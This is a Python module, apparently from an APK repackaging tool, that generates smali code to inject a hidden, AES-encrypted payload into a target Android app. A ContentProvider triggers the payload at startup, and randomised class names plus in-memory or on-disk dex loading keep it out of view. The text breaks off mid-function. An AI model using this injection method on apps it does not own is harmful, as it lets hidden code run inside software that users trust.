#!/usr/bin/python3
# -*- coding: utf-8 -*-
"""
ProviderInject —— "零改 dex" 注入。

前情：模式 1/3 的壳要在 attachBaseContext 里反射把 App 的 dex 塞进
BaseDexClassLoader（pathList / dexElements / makePathElements）。这些成员在
Android 10+ 属于隐藏 API，必须配合 setHiddenApiExemptions 才能用，机型/系统
版本差异很大；一旦失败，宿主 dex 加载不进来，App 一启动就是
ClassNotFoundException —— 表现就是"打开就闪退"。

本模块给出一条完全不碰宿主 dex、不碰隐藏 API 的路：

    <provider android:name="Lcom/<a>/<b>/<c>Provider;" authorities="<pkg>.apkhook"/>

ContentProvider 由系统在 installContentProviders 阶段实例化并调用 onCreate()，
那里直接调 payload 的 guard.run(context)。整条链路只用公开 API：

  * 不替换 android:name，不反射委派 Application；
  * 不反编译/回编译宿主任何 dex（不需要 baksmali/smali 处理宿主代码）；
  * payload + provider 单独编成一个新 classesN.dex，Android 5.0+ 原生加载。

代价：做不了 dex 加密（宿主的 dex 仍然是明文躺在 APK 里），所以定位是"能跑起来
的注入"，而不是加固。要加密请用模式 1/3。

取证通道：provider 的 onCreate 会安装一个 Thread.UncaughtExceptionHandler，
并把每一步、以及任何未捕获异常的完整栈，追加到
`Android/data/<pkg>/files/apkhook_probe.log`。真机上闪退也能知道停在哪一步、
崩在哪个类哪一行，不必连电脑抓 logcat。

注意：这里的 smali 刻意写成"直线代码"——不用 try/catch 包住调用点，
返回的 int 也放到独立寄存器，避免 ART 校验器在类型合并处报 VerifyError
（一旦 VerifyError，系统只会跳过 provider，不写日志、不闪退，很难判断）。
"""
import os
import random
import string

from .FsSafe import write_bytes

PROBE_TEMPLATE = """.class public final L{package}/{probe};
.super Ljava/lang/Object;
.implements Ljava/lang/Thread$UncaughtExceptionHandler;

.field private static ctx:Landroid/content/Context;

.field private static prev:Ljava/lang/Thread$UncaughtExceptionHandler;

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static install(Landroid/content/Context;)V
    .locals 2
    :try_start_0
    sput-object p0, L{package}/{probe};->ctx:Landroid/content/Context;
    invoke-static {{}}, Ljava/lang/Thread;->getDefaultUncaughtExceptionHandler()Ljava/lang/Thread$UncaughtExceptionHandler;
    move-result-object v0
    sput-object v0, L{package}/{probe};->prev:Ljava/lang/Thread$UncaughtExceptionHandler;
    new-instance v1, L{package}/{probe};
    invoke-direct {{v1}}, L{package}/{probe};-><init>()V
    invoke-static {{v1}}, Ljava/lang/Thread;->setDefaultUncaughtExceptionHandler(Ljava/lang/Thread$UncaughtExceptionHandler;)V
    const-string v0, "0 probe:installed"
    invoke-static {{v0}}, L{package}/{probe};->ws(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    :catch_0
    return-void
.end method

.method public static ws(Ljava/lang/String;)V
    .locals 1
    sget-object v0, L{package}/{probe};->ctx:Landroid/content/Context;
    invoke-static {{v0, p0}}, L{package}/{probe};->w(Landroid/content/Context;Ljava/lang/String;)V
    return-void
.end method

.method public static w(Landroid/content/Context;Ljava/lang/String;)V
    .locals 4
    :try_start_0
    sput-object p0, L{package}/{probe};->ctx:Landroid/content/Context;
    const/4 v0, 0x0
    invoke-virtual {{p0, v0}}, Landroid/content/Context;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;
    move-result-object v0
    new-instance v1, Ljava/io/File;
    const-string v2, "{log_name}"
    invoke-direct {{v1, v0, v2}}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
    new-instance v0, Ljava/io/FileOutputStream;
    const/4 v3, 0x1
    invoke-direct {{v0, v1, v3}}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;Z)V
    invoke-virtual {{p1}}, Ljava/lang/String;->getBytes()[B
    move-result-object v1
    invoke-virtual {{v0, v1}}, Ljava/io/FileOutputStream;->write([B)V
    const-string v1, "\\n"
    invoke-virtual {{v1}}, Ljava/lang/String;->getBytes()[B
    move-result-object v1
    invoke-virtual {{v0, v1}}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {{v0}}, Ljava/io/FileOutputStream;->flush()V
    invoke-virtual {{v0}}, Ljava/io/FileOutputStream;->close()V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    :catch_0
    return-void
.end method

.method public static wt(Ljava/lang/String;Ljava/lang/Throwable;)V
    .locals 2
    :try_start_0
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {{v0}}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {{v0, p0}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    if-eqz p1, :flush
    const-string v1, "\\n"
    invoke-virtual {{v0, v1}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-static {{p1}}, Landroid/util/Log;->getStackTraceString(Ljava/lang/Throwable;)Ljava/lang/String;
    move-result-object v1
    invoke-virtual {{v0, v1}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :flush
    invoke-virtual {{v0}}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    invoke-static {{v0}}, L{package}/{probe};->ws(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    :catch_0
    return-void
.end method

.method public static flushShell(Landroid/content/Context;)V
    .locals 1
    :try_start_0
    invoke-static {{p0}}, Lcom/sakuqi/steady/ProxyUtils;->flush(Landroid/content/Context;)V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    :catch_0
    return-void
.end method

.method public uncaughtException(Ljava/lang/Thread;Ljava/lang/Throwable;)V
    .locals 2
    :try_start_0
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {{v0}}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "FATAL thread="
    invoke-virtual {{v0, v1}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    if-eqz p1, :noname
    invoke-virtual {{p1}}, Ljava/lang/Thread;->getName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {{v0, v1}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :noname
    invoke-virtual {{v0}}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    invoke-static {{v0, p2}}, L{package}/{probe};->wt(Ljava/lang/String;Ljava/lang/Throwable;)V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    :catch_0
    sget-object v0, L{package}/{probe};->prev:Ljava/lang/Thread$UncaughtExceptionHandler;
    if-eqz v0, :done
    invoke-interface {{v0, p1, p2}}, Ljava/lang/Thread$UncaughtExceptionHandler;->uncaughtException(Ljava/lang/Thread;Ljava/lang/Throwable;)V
    :done
    return-void
.end method
"""

PROVIDER_TEMPLATE = """.class public final L{descriptor};
.super Landroid/content/ContentProvider;

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Landroid/content/ContentProvider;-><init>()V
    return-void
.end method

.method public onCreate()Z
    .locals 5
    invoke-virtual {{p0}}, Landroid/content/ContentProvider;->getContext()Landroid/content/Context;
    move-result-object v0
    if-eqz v0, :nocontext
{preflush}
    invoke-static {{v0}}, L{probe};->install(Landroid/content/Context;)V
    const-string v1, "1 provider:onCreate reached"
    invoke-static {{v0, v1}}, L{probe};->w(Landroid/content/Context;Ljava/lang/String;)V
{keepstart}    {invoke}
    const-string v1, "2 provider:payload start returned"
    invoke-static {{v0, v1}}, L{probe};->w(Landroid/content/Context;Ljava/lang/String;)V
    :nocontext
    const/4 v2, 0x1
    return v2
.end method

.method public query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;
    .locals 1
    const/4 v0, 0x0
    return-object v0
.end method

.method public getType(Landroid/net/Uri;)Ljava/lang/String;
    .locals 1
    const/4 v0, 0x0
    return-object v0
.end method

.method public insert(Landroid/net/Uri;Landroid/content/ContentValues;)Landroid/net/Uri;
    .locals 1
    const/4 v0, 0x0
    return-object v0
.end method

.method public delete(Landroid/net/Uri;Ljava/lang/String;[Ljava/lang/String;)I
    .locals 1
    const/4 v0, 0x0
    return v0
.end method

.method public update(Landroid/net/Uri;Landroid/content/ContentValues;Ljava/lang/String;[Ljava/lang/String;)I
    .locals 1
    const/4 v0, 0x0
    return v0
.end method
"""

# ---------------------------------------------------------------------------
# 模式 6：加密 payload（assets/apkhook/payload.bin）→ 内存 dex 加载
#
# 为什么不复用模式 1 的壳：Android 15+ 把 VMRuntime.setHiddenApiExemptions 列为
# blocked，Reflection 一调就是 "api=blocked ... denied"，
# 于是 DexPathList.makePathElements / dexElements 全部拿不到 —— 换壳加密宿主 dex
# 这条路在 Android 15/16/17 上用纯 Java 无解（真机 logcat 已实测确认）。
#
# 但 InMemoryDexClassLoader(ByteBuffer, ClassLoader) 是 **公开 API（API 26+）**，
# 不需要任何反射。所以：宿主 dex 原地不动（系统自己加载），只把 payload 加密
# 放进 assets，运行时读出来 AES 解密 → InMemoryDexClassLoader → 反射调 start()。
# 效果与模式 1 的目标一致（payload 注入 + 落盘加密），但不碰隐藏 API。
PAYLOAD_LOADER_TEMPLATE = """.class public final L{package}/{loader};
.super Ljava/lang/Object;

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static run(Landroid/content/Context;)V
    .locals 9
    :try_start_0
    # ---- 1) 从 APK 里读 assets/apkhook/payload.bin ----
    # 用 ZipFile 直接读自己的 APK：AssetManager.open 在这台机器上读出来是 0 字节
    # （真机实测），而 ZipFile 这条路在壳里已经验证可用。
    invoke-virtual {{p0}}, Landroid/content/Context;->getApplicationInfo()Landroid/content/pm/ApplicationInfo;
    move-result-object v0
    iget-object v0, v0, Landroid/content/pm/ApplicationInfo;->sourceDir:Ljava/lang/String;

    new-instance v1, Ljava/util/zip/ZipFile;
    invoke-direct {{v1, v0}}, Ljava/util/zip/ZipFile;-><init>(Ljava/lang/String;)V

    const-string v2, "assets/{assets_dir}/payload.bin"
    invoke-virtual {{v1, v2}}, Ljava/util/zip/ZipFile;->getEntry(Ljava/lang/String;)Ljava/util/zip/ZipEntry;
    move-result-object v3

    invoke-virtual {{v1, v3}}, Ljava/util/zip/ZipFile;->getInputStream(Ljava/util/zip/ZipEntry;)Ljava/io/InputStream;
    move-result-object v2

    new-instance v0, Ljava/io/ByteArrayOutputStream;
    invoke-direct {{v0}}, Ljava/io/ByteArrayOutputStream;-><init>()V

    const/16 v3, 0x2000
    new-array v3, v3, [B

    :loop
    invoke-virtual {{v2, v3}}, Ljava/io/InputStream;->read([B)I
    move-result v4
    if-ltz v4, :eof
    const/4 v5, 0x0
    invoke-virtual {{v0, v3, v5, v4}}, Ljava/io/ByteArrayOutputStream;->write([BII)V
    goto :loop

    :eof
    invoke-virtual {{v2}}, Ljava/io/InputStream;->close()V
    invoke-virtual {{v1}}, Ljava/util/zip/ZipFile;->close()V
    invoke-virtual {{v0}}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B
    move-result-object v0


    # ---- 2) AES/ECB/PKCS7 解密（与打包端 EncryptFile.py 同 key 同模式）----
    const-string v1, "{aes_key}"
    const-string v2, "UTF-8"
    invoke-virtual {{v1, v2}}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B
    move-result-object v1

    new-instance v2, Ljavax/crypto/spec/SecretKeySpec;
    const-string v3, "AES"
    invoke-direct {{v2, v1, v3}}, Ljavax/crypto/spec/SecretKeySpec;-><init>([BLjava/lang/String;)V

    const-string v1, "AES/ECB/PKCS5Padding"
    invoke-static {{v1}}, Ljavax/crypto/Cipher;->getInstance(Ljava/lang/String;)Ljavax/crypto/Cipher;
    move-result-object v1

    const/4 v3, 0x2
    invoke-virtual {{v1, v3, v2}}, Ljavax/crypto/Cipher;->init(ILjava/security/Key;)V
    invoke-virtual {{v1, v0}}, Ljavax/crypto/Cipher;->doFinal([B)[B
    move-result-object v0

    # ---- 3) InMemoryDexClassLoader（公开 API，无需隐藏 API）----
    # 注意：openInMemoryDexFiles() 只认 **direct** ByteBuffer。
    # 用 ByteBuffer.wrap(byte[]) 会抛 java.io.IOException: Bad range（真机实测）。
    # 同时把解密结果落盘一份，排障时可以直接 pull 下来比对（排障用，可留）。
    # 这段必须自己包 try/catch：getExternalFilesDir 在部分机器/受限存储上返回 null，
    # 一旦抛 NPE 会把整个 payload 加载带崩（v2 的真实坑）。
    :try_start_dbg
    const/4 v6, 0x0
    invoke-virtual {{p0, v6}}, Landroid/content/Context;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;
    move-result-object v6

    if-eqz v6, :no_dbg

    new-instance v7, Ljava/io/File;
    const-string v8, "payload_dec.dex"
    invoke-direct {{v7, v6, v8}}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    new-instance v6, Ljava/io/FileOutputStream;
    invoke-direct {{v6, v7}}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V
    invoke-virtual {{v6, v0}}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {{v6}}, Ljava/io/FileOutputStream;->flush()V
    invoke-virtual {{v6}}, Ljava/io/FileOutputStream;->close()V
    :try_end_dbg
    .catch Ljava/lang/Throwable; {{:try_start_dbg .. :try_end_dbg}} :catch_dbg

    :catch_dbg
    :no_dbg

    array-length v2, v0
    invoke-static {{v2}}, Ljava/nio/ByteBuffer;->allocateDirect(I)Ljava/nio/ByteBuffer;
    move-result-object v2

    invoke-virtual {{v2, v0}}, Ljava/nio/ByteBuffer;->put([B)Ljava/nio/ByteBuffer;
    move-result-object v3

    const/4 v3, 0x0
    invoke-virtual {{v2, v3}}, Ljava/nio/ByteBuffer;->position(I)Ljava/nio/ByteBuffer;
    move-result-object v3

    invoke-virtual {{p0}}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v4

    new-instance v5, Ldalvik/system/InMemoryDexClassLoader;
    invoke-direct {{v5, v2, v4}}, Ldalvik/system/InMemoryDexClassLoader;-><init>(Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;)V

    # ---- 4) 反射调 payload 的 start(Context) ----
    const-string v0, "{payload_dotted}"
    const/4 v1, 0x1
    invoke-static {{v0, v1, v5}}, Ljava/lang/Class;->forName(Ljava/lang/String;ZLjava/lang/ClassLoader;)Ljava/lang/Class;
    move-result-object v0

    const-string v1, "start"
    const/4 v3, 0x1
    new-array v3, v3, [Ljava/lang/Class;
    const/4 v4, 0x0
    const-class v5, Landroid/content/Context;
    aput-object v5, v3, v4
    invoke-virtual {{v0, v1, v3}}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0

    const/4 v1, 0x1
    new-array v1, v1, [Ljava/lang/Object;
    const/4 v3, 0x0
    aput-object p0, v1, v3
    const/4 v3, 0x0
    invoke-virtual {{v0, v3, v1}}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    const-string v0, "3 loader: payload started"
    invoke-static {{p0, v0}}, L{package}/{probe};->w(Landroid/content/Context;Ljava/lang/String;)V
    return-void

    :catch_0
    move-exception v0
    const-string v1, "X loader: payload load failed"
    invoke-static {{v1, v0}}, L{package}/{probe};->wt(Ljava/lang/String;Ljava/lang/Throwable;)V
    # 失败必须同时进 logcat：probe 文件在部分机型上读不到，
    # 没有这行就只能看到「payload started 之后什么都没发生」。
    const-string v2, "{log_tag}"
    invoke-static {{v2, v1, v0}}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I
    return-void
.end method
"""

# ---------------------------------------------------------------------------
# 模式 6 的低版本版 loader（minSdk < 26，或调用方显式要 strategy='disk'）
#
# InMemoryDexClassLoader 是 API 26 才有的类，min_sdk 21~25 的包引用它会在
# 类加载阶段就 NoClassDefFoundError。v2 的处理是"直接降级成明文 payload"，
# 等于把加密白做了。v3 改成：解密后落到 context.getFilesDir()/payload.dex（只读），
# 再 new DexClassLoader(...) —— 全是公开 API，API 21 起就有，不需要隐藏 API。
# ---------------------------------------------------------------------------
DEX_LOADER_TEMPLATE = """.class public final L{package}/{loader};
.super Ljava/lang/Object;

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static run(Landroid/content/Context;)V
    .locals 15
    :try_start_0
    # ---- 1) 从自己的 APK 里读 assets/{assets_dir}/payload.bin ----
    invoke-virtual {{p0}}, Landroid/content/Context;->getApplicationInfo()Landroid/content/pm/ApplicationInfo;
    move-result-object v0
    iget-object v0, v0, Landroid/content/pm/ApplicationInfo;->sourceDir:Ljava/lang/String;

    new-instance v1, Ljava/util/zip/ZipFile;
    invoke-direct {{v1, v0}}, Ljava/util/zip/ZipFile;-><init>(Ljava/lang/String;)V

    const-string v2, "assets/{assets_dir}/payload.bin"
    invoke-virtual {{v1, v2}}, Ljava/util/zip/ZipFile;->getEntry(Ljava/lang/String;)Ljava/util/zip/ZipEntry;
    move-result-object v3

    invoke-virtual {{v1, v3}}, Ljava/util/zip/ZipFile;->getInputStream(Ljava/util/zip/ZipEntry;)Ljava/io/InputStream;
    move-result-object v2

    new-instance v0, Ljava/io/ByteArrayOutputStream;
    invoke-direct {{v0}}, Ljava/io/ByteArrayOutputStream;-><init>()V

    const/16 v3, 0x2000
    new-array v3, v3, [B

    :loop
    invoke-virtual {{v2, v3}}, Ljava/io/InputStream;->read([B)I
    move-result v4
    if-ltz v4, :eof
    const/4 v5, 0x0
    invoke-virtual {{v0, v3, v5, v4}}, Ljava/io/ByteArrayOutputStream;->write([BII)V
    goto :loop

    :eof
    invoke-virtual {{v2}}, Ljava/io/InputStream;->close()V
    invoke-virtual {{v1}}, Ljava/util/zip/ZipFile;->close()V
    invoke-virtual {{v0}}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B
    move-result-object v0

    # ---- 2) AES/ECB/PKCS5 解密（与打包端 EncryptFile.py 同 key 同模式）----
    const-string v1, "{aes_key}"
    const-string v2, "UTF-8"
    invoke-virtual {{v1, v2}}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B
    move-result-object v1

    new-instance v2, Ljavax/crypto/spec/SecretKeySpec;
    const-string v3, "AES"
    invoke-direct {{v2, v1, v3}}, Ljavax/crypto/spec/SecretKeySpec;-><init>([BLjava/lang/String;)V

    const-string v1, "AES/ECB/PKCS5Padding"
    invoke-static {{v1}}, Ljavax/crypto/Cipher;->getInstance(Ljava/lang/String;)Ljavax/crypto/Cipher;
    move-result-object v1

    const/4 v3, 0x2
    invoke-virtual {{v1, v3, v2}}, Ljavax/crypto/Cipher;->init(ILjava/security/Key;)V
    invoke-virtual {{v1, v0}}, Ljavax/crypto/Cipher;->doFinal([B)[B
    move-result-object v0

    # ---- 3) 落到 dataDir/files/payload.dex，并设成只读 ----
    # 路径直接用 ApplicationInfo.dataDir 拼：第 1 步读 sourceDir 用的就是同一个对象，
    # 一定能拿到；而 getFilesDir()/getDir() 在 MIUI(Android 15) 上实测返回 null，
    # 旧逻辑拿到 null 会跳过后面全部步骤却照样打「payload started」，成了隐性失败。
    # 先比长度做幂等：文件已存在且大小与解密结果一致就直接复用（省掉一次 re-oat）。
    invoke-virtual {{p0}}, Landroid/content/Context;->getApplicationInfo()Landroid/content/pm/ApplicationInfo;
    move-result-object v5
    iget-object v5, v5, Landroid/content/pm/ApplicationInfo;->dataDir:Ljava/lang/String;

    new-instance v6, Ljava/lang/StringBuilder;
    invoke-direct {{v6}}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {{v6, v5}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "/files"
    invoke-virtual {{v6, v5}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {{v6}}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v7

    # 目录不存在就自己建：首次启动时 <dataDir>/files 可能还没被系统创建，
    # 这时 FileOutputStream 会抛 ENOENT（真机实测的原始报错）。
    new-instance v6, Ljava/io/File;
    invoke-direct {{v6, v7}}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    invoke-virtual {{v6}}, Ljava/io/File;->mkdirs()Z

    new-instance v6, Ljava/lang/StringBuilder;
    invoke-direct {{v6}}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {{v6, v7}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "/payload.dex"
    invoke-virtual {{v6, v5}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {{v6}}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v5

    new-instance v3, Ljava/io/File;
    invoke-direct {{v3, v5}}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    invoke-virtual {{v3}}, Ljava/io/File;->exists()Z
    move-result v2

    if-nez v2, :write

    invoke-virtual {{v3}}, Ljava/io/File;->length()J
    move-result-wide v10

    array-length v2, v0
    int-to-long v12, v2

    cmp-long v14, v10, v12
    if-eqz v14, :reuse

    # 长度不一致（旧文件/写了一半）→ 重写
    goto :write

    :reuse
    const-string v2, "disk: reuse cached payload.dex"
    invoke-static {{p0, v2}}, L{package}/{loader};->note(Landroid/content/Context;Ljava/lang/String;)V
    goto :ready

    :write
    invoke-virtual {{v3}}, Ljava/io/File;->delete()Z

    new-instance v4, Ljava/io/FileOutputStream;
    invoke-direct {{v4, v3}}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V
    invoke-virtual {{v4, v0}}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {{v4}}, Ljava/io/FileOutputStream;->flush()V
    invoke-virtual {{v4}}, Ljava/io/FileOutputStream;->close()V

    invoke-virtual {{v3}}, Ljava/io/File;->setReadOnly()Z

    const-string v2, "disk: payload.dex written"
    invoke-static {{p0, v2}}, L{package}/{loader};->note(Landroid/content/Context;Ljava/lang/String;)V

    goto :ready

    :ready

    # ---- 4) DexClassLoader（公开 API，API 21+ 全版本可用）----
    const-string v2, "disk: classloader"
    invoke-static {{p0, v2}}, L{package}/{loader};->note(Landroid/content/Context;Ljava/lang/String;)V
    new-instance v4, Ldalvik/system/DexClassLoader;
    invoke-virtual {{v3}}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v5
    const/4 v6, 0x0
    invoke-virtual {{p0}}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v8
    invoke-direct {{v4, v5, v7, v6, v8}}, Ldalvik/system/DexClassLoader;-><init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/ClassLoader;)V

    # ---- 5) 反射调 payload 的 start(Context) ----
    const-string v5, "{payload_dotted}"
    const/4 v6, 0x1
    invoke-static {{v5, v6, v4}}, Ljava/lang/Class;->forName(Ljava/lang/String;ZLjava/lang/ClassLoader;)Ljava/lang/Class;
    move-result-object v5

    const-string v6, "start"
    const/4 v7, 0x1
    new-array v7, v7, [Ljava/lang/Class;
    const/4 v8, 0x0
    const-class v9, Landroid/content/Context;
    aput-object v9, v7, v8
    invoke-virtual {{v5, v6, v7}}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v5

    const/4 v6, 0x1
    new-array v6, v6, [Ljava/lang/Object;
    const/4 v7, 0x0
    aput-object p0, v6, v7
    const/4 v7, 0x0
    invoke-virtual {{v5, v7, v6}}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;

    :skip
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    const-string v0, "3 loader(dex): payload started"
    invoke-static {{p0, v0}}, L{package}/{probe};->w(Landroid/content/Context;Ljava/lang/String;)V
    const-string v0, "disk: payload started"
    invoke-static {{p0, v0}}, L{package}/{loader};->note(Landroid/content/Context;Ljava/lang/String;)V
    return-void

    :catch_0
    move-exception v0
    const-string v1, "X loader(dex): payload load failed"
    invoke-static {{v1, v0}}, L{package}/{probe};->wt(Ljava/lang/String;Ljava/lang/Throwable;)V
    # 同内存模板：失败要进 logcat，否则真机上只看到 probe 文件，排障全靠猜。
    const-string v2, "{log_tag}"
    invoke-static {{v2, v1, v0}}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I
    return-void
.end method

# 诊断日志：往 filesDir/{log_name} 追加一行（带 pid）。
# 现场排障时不用连 logcat，直接 adb pull 这个文件就能看出走的哪条加载路径。
.method private static note(Landroid/content/Context;Ljava/lang/String;)V
    .locals 5
    const-string v3, "{log_tag}"
    invoke-static {{v3, p1}}, Landroid/util/Log;->i(Ljava/lang/String;Ljava/lang/String;)I
    # 同一行同时写进外部探针文件：部分机型（MIUI/ColorOS）会静默丢弃应用日志，
    # 只有 /sdcard/Android/data/<pkg>/files/ 下的文件还能 pull 出来。
    invoke-static {{p0, p1}}, L{package}/{probe};->w(Landroid/content/Context;Ljava/lang/String;)V
    :try_start_0
    invoke-virtual {{p0}}, Landroid/content/Context;->getFilesDir()Ljava/io/File;
    move-result-object v0
    if-nez v0, :ret

    new-instance v1, Ljava/io/File;
    const-string v2, "{log_name}"
    invoke-direct {{v1, v0, v2}}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    new-instance v0, Ljava/io/FileOutputStream;
    const/4 v2, 0x1
    invoke-direct {{v0, v1, v2}}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;Z)V

    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {{v1}}, Ljava/lang/StringBuilder;-><init>()V
    invoke-static {{}}, Landroid/os/Process;->myPid()I
    move-result v2
    invoke-virtual {{v1, v2}}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v2, " "
    invoke-virtual {{v1, v2}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {{v1, p1}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v2, "\\n"
    invoke-virtual {{v1, v2}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {{v1}}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {{v1}}, Ljava/lang/String;->getBytes()[B
    move-result-object v1
    invoke-virtual {{v0, v1}}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {{v0}}, Ljava/io/FileOutputStream;->close()V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0

    :ret
    return-void

    :catch_0
    return-void
.end method
"""

_ALPHABET = string.ascii_lowercase


def _rand(n=8, rng=None):
    rng = rng or random
    return ''.join(rng.choice(_ALPHABET) for _ in range(n))


def BuildPayloadLoader(payload_root, vars, aes_key=None, seed=None,
                       min_sdk=None, strategy=None, assets_dir=None,
                       log_name=None, log_tag=None):
    """生成 payload 解密 + 加载器（模式 6 专用）。

    和 provider 写在同一个 smali 包里（同一个 dex），provider 的 onCreate 调
    `L<loader>;->run(Landroid/content/Context;)V`。

    :param min_sdk: 目标 APK 的 minSdkVersion（只用于推导 strategy，可为 None）
    :param strategy: 'memory' | 'disk'；None 时按 min_sdk 推导（见下）
        * 'memory'：InMemoryDexClassLoader，解密结果只进内存（API 26+，v2 行为）
        * 'disk'：解密到 context.getFilesDir()/payload.dex（只读）+ DexClassLoader，
          API 21 起可用；低版本不再把 payload 降级成明文
    :param assets_dir: 资产子目录名，对应 meta-data apkhook_assets（缺省 apkhook）
    :param log_name: disk 版诊断日志文件名（缺省 apkhook_loader.log）
    :return: dict(descriptor, class, smali, payload_dotted, mode, strategy)
    """
    if aes_key is None:
        from .config import OPTIONS
        aes_key = OPTIONS['AESCryptKey']
    pkg_dir = f"com/{vars['a']}/{vars['b']}"
    loader = f"{vars['c']}Loader"
    probe = f"{vars['c']}Probe"
    payload_dotted = vars['descriptor'].lstrip('L').rstrip(';').replace('/', '.')
    assets_dir = assets_dir or 'apkhook'
    log_name = log_name or 'apkhook_loader.log'

    if strategy is None:
        # 兜底：调用方没给策略时按最保守的路走。minSdk 未知或 <26 一律磁盘版，
        # 免得低版本设备在类加载阶段就撞 InMemoryDexClassLoader 的 NoClassDefFoundError。
        strategy = 'disk' if (min_sdk is None or int(min_sdk) < 26) else 'memory'
    strategy = 'disk' if str(strategy).lower() == 'disk' else 'memory'

    use_disk = strategy == 'disk'
    template = DEX_LOADER_TEMPLATE if use_disk else PAYLOAD_LOADER_TEMPLATE
    body = template.format(
        package=pkg_dir, loader=loader, probe=probe,
        aes_key=aes_key, payload_dotted=payload_dotted,
        assets_dir=assets_dir, log_name=log_name,
        log_tag=log_tag or 'apkhook')

    smali_dir = os.path.join(payload_root, 'com', vars['a'], vars['b'])
    os.makedirs(smali_dir, exist_ok=True)
    smali_path = os.path.join(smali_dir, f"{loader}.smali")
    write_bytes(smali_path, body.encode('utf-8'))
    return {
